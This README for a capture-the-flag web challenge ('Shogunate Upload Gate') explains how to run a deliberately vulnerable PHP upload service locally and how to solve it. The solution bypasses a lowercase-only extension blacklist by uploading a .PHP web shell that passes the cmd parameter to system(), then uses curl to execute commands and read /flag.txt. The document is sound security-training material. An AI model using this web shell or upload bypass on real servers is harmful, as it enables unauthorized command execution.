# Shogunate Upload Gate (CTF)

Small upload-themed web challenge. The service runs a PHP upload form with a blacklist-based extension check and a short-lived uploads directory.

## Host the challenge locally
- **Requirements:** Docker + Docker Compose.
- **One-liner:** `docker compose up --build` (starts on http://localhost:5008).
- **Manual build/run:** `docker build -t shogunate . && docker run --rm -p 5008:80 shogunate`.
- The cleanup loop in `entrypoint.sh` wipes everything in `uploads/` every ~10 seconds, so grab your upload quickly.

## Solving path (intended)
The flag lives at `/flag.txt` outside the web root, so `http://host/flag.txt` 404s. The upload filter only blocks lowercase extensions; using `.PHP` (uppercase) slips past `pathinfo(..., PATHINFO_EXTENSION)` and is still executed by PHP.

Steps:
1) Create a payload (simple web shell) with an uppercase extension:
```bash
cat > payload.PHP <<'EOF'
<?php
// basic passthrough web shell
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
EOF
```
2) Open `http://localhost:5008/`, upload `payload.PHP`, and note the returned `uploads/<random>.PHP` URL. (Do this fast before the cleaner removes it.)
3) Click/visit that link and control the shell via `?cmd=...`, e.g.:
```bash
curl "http://localhost:5008/uploads/<random>.PHP?cmd=cat%20/flag.txt"
```
It reads `/flag.txt` (reachable from the container FS) and prints the flag.

## File map
- `compose.yaml` — Docker Compose service exposing port 5008.
- `Dockerfile` — PHP 8.3 alpine image, moves `flag.txt` to `/flag.txt` (not web-served).
- `entrypoint.sh` — starts PHP built-in server and cleans `uploads/` on a timer.
- `index.php` — upload form + validation.
- `uploads/` — writable upload target cleared regularly.
